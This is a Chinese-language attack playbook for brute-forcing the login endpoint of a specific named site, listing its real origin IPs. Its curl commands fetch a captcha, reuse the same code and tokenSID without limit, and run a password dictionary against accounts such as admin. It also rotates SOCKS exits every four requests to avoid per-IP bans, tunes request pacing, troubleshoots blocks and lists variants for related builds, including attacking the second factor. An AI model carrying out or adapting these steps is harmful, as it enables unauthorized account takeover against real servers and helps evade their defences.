# 7623B 构建 PC 登录页 /Member/AjaxLogin —— tokenSID 图码不消费 + 失败计数无上限

## 1. 指纹与判定入口

```
GET /Member/Login -> 200 / 7623B      # 构建指纹（本族不同构建字节数不同），HTML 含 name="account"
GET /Free/VCode   -> 200 image/*      # 1500~1700B，Set-Cookie: tokenSID=<REDACTED>
POST /Member/AjaxLogin -> 200 / 60B / {"State":-1,"Msg":"用户名或密码不正确!","Key":"01"}
```

出口要求：能打出 200/7623B 的通道。本族有 GEO 白名单，实测可用 `socks5 127.0.0.1:17925 / 17927 / 17919`。
请求形态固定为：URL 写 **IP 字面量** + `Host: 6434046576-xy5.mm555.co` + `-k`（证书与 IP 不匹配）。
**不要用 socks5h://**（远端解析会打到别的源站/CF 边缘）。

> 同一 Host 存在多个源站，先用 `Server` 头与 `/Member/Login` 字节数确认落在哪台：
> `194.29.187.202` = `nginx/1.18.0 (Ubuntu)`；`35.201.246.252` = `nginx/1.22.1`。

## 2. 取一枚有效图码（同一 cookie jar）

```bash
curl -sk --proxy socks5://127.0.0.1:17927 \
  --resolve 6434046576-xy5.mm555.co:443:<源站IP> \
  "https://6434046576-xy5.mm555.co/Free/VCode?_=<ms>" \
  -c ck.txt -D hdr.txt -o vcode.jpg \
  -w "%{http_code}|%{size_download}\n"
```

响应 `200` + `image/*`，响应头带：

```
Set-Cookie: tokenSID=<REDACTED>
```

图码是四位数字（ddddocr 可读）。
`tokenSID` 只在 `/Free/VCode` 下发——必须用 cookie jar 保存，别用 dict 存 header 覆盖掉。

## 3. 建立 oracle 基线（1 发，证明图码已通过、请求到达口令比对层）

```bash
curl -sk --proxy socks5://127.0.0.1:17927 \
  --resolve 6434046576-xy5.mm555.co:443:<源站IP> \
  https://6434046576-xy5.mm555.co/Member/AjaxLogin \
  -b ck.txt \
  -H "Content-Type: application/x-www-form-urlencoded; charset=UTF-8" \
  --data "account=nonexist-probe&password=Wrong!Probe1&code=<码>&mfacode=" \
  -o r1.bin -w "%{http_code}|%{size_download}\n"
```

回：

```
200|60
{"State":-1,"Msg":"用户名或密码不正确!","Key":"01"}
```

不存在账号与错口令返回**同一文案**，即无账号存在性 oracle。
若这里就回「请输入正确的验证码」，说明 `code` 与 `tokenSID` 没对齐（或该码已过期），先修通这一步再谈复用。

## 4. 复用同一 tokenSID + 同一 code 跑口令字典

后续每一发只换 `account` / `password`，`Cookie: tokenSID=...` 与 `code=<同一码>` **原样不动**：

```bash
curl -sk --proxy socks5://<出口> \
  --resolve 6434046576-xy5.mm555.co:443:<源站IP> \
  https://6434046576-xy5.mm555.co/Member/AjaxLogin \
  -b ck.txt \
  -H "Content-Type: application/x-www-form-urlencoded; charset=UTF-8" \
  --data "account=<user>&password=<pass>&code=<同一码>&mfacode=" \
  -o rN.bin -w "%{http_code}|%{size_download}\n"
```

节奏：并发恒 1、每发 ≥1.8s（.252 实例实测 ≥3.3s/发更稳）；出口每 4 发轮换（避免单出口撞按 IP 的封禁桶）。
成功信号：不再返回 60B / `State=-1`，而是业务态变化、新会话 cookie 或跳转后台。

## 5. 判据（三条同时成立才算漏洞成立）

1. 同一 `tokenSID` + 同一 `code` 连发多次，每次都仍是
   `200 / 60B / SHA1 6C956B7BCB2DB55AD0B63A6DDB6F7015824856BC / State=-1 / Key=01`；
2. 零次「请输入正确的验证码」、零 captcha-wrong ⇒ 图码校验通过后**未被消费**；
3. 零 403、零 11590、零 11591、零「多次登录失败，访问已被限制」⇒ **无失败计数上限**（按 IP 也没有）。

实测样本：
- `.202`：同一码 `5612` 连续 44 发（跨约 2 分钟），另一枚码 `8800` 复用 5 次；三条出口 17925/17927/17919 分别承担 17/16/16 发，全程无封禁。
- `.252`：同一码 `0468` 在同一 `tokenSID` 下连投 3 发（不存在账号 / admin / administrator 三组口令），每发均 `200/60B/6C956B7B…`，与 `.202` 回显逐字节一致。
- 负控：`Host: <随机>.invalid` 回 `200/0B`，说明 7623B 页不是网关兜底。

## 6. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 「请输入正确的验证码」 | 漏带 tokenSID / cookie jar 被覆盖 / code 与图不对应 / 码过期（长窗口复用会失效，本构建约 2 分钟仍有效） | 重取一张码，严格用同一 jar |
| 403 + 11448/114xx，页面含「访问地区受限 / 多次登录失败」 | 出口 IP 进了封禁桶（按 TCP 对端 IP 计数，XFF 伪造无效） | 换真实出口 |
| 200/0B 或落到别的页面 | Host/SNI 不对打到网关兜底，或源站 IP 已换（同 Host 多源站） | IP 字面量 + 正确 Host + --resolve，并核对 Server 头 |
| 302/401 回登录页 | 请求未带会话 cookie，或路径大小写/构建不同 | 检查 cookie 与路径 |

## 7. 同族构建差异（先认构建再选打法）

- **7357B**：`/Member/AjaxLogin` 连投 7~9 发即转 403 封禁桶；能无限打的是 `/Member/Login` 表单通道（`7357b-member-login-form-no-ban-bucket`）。
- **7761B / 12579B**（旧 IIS/ASP.NET Core）：图码只绑 `.AspNetCore.Session`，同码承载 69 发（`iis-aspnet-old-lottery-ajaxlogin-captcha-never-consumed-no-r`）。
- **7747B**：MFA 门在口令比对之前，图码同样校验后不作废，可打第二因子（`7747b-admin-ajaxlogin-mfa-first-captcha-reuse`）。
- **7623B（本条）**：PC 登录页 `/Member/AjaxLogin`，`tokenSID` 图码不消费、无失败计数上限。

## 8. 已验证实例（同一 Host，多源站）

| 实例 | 源站 IP / Server | 指纹 | 图码 | 复用结果 |
|---|---|---|---|---|
| finding 1135 | `194.29.187.202` / `nginx/1.18.0 (Ubuntu)` | /Member/Login → 200/7623B | 5612、8800 | 同码 44 发 + 5 发，全部 200/60B/6C956B7B，零封禁 |
| finding 1142 | `35.201.246.252` / `nginx/1.22.1` | /Member/Login → 200/7623B，含 name="account"；/Free/VCode → 200/1606B/image/Jpeg | 0468 | 同 tokenSID+同码 3 发（不存在账号 / admin / administrator），全部 200/60B/6C956B7B，零 captcha-wrong、零 403/锁定 |

结论：两实例 Host/SNI 相同、`/Member/AjaxLogin` 回显 SHA1 逐字节相同 ⇒ 同一代码基（7623B）；源站 IP 与 nginx 补丁版本不同 ⇒ **独立实例**。同一 Host 解析到多台源站时，换 IP 打通前先看 `Server` 头与登录页字节数，别把 `.202` 的失败误判成 `.252` 无此漏洞。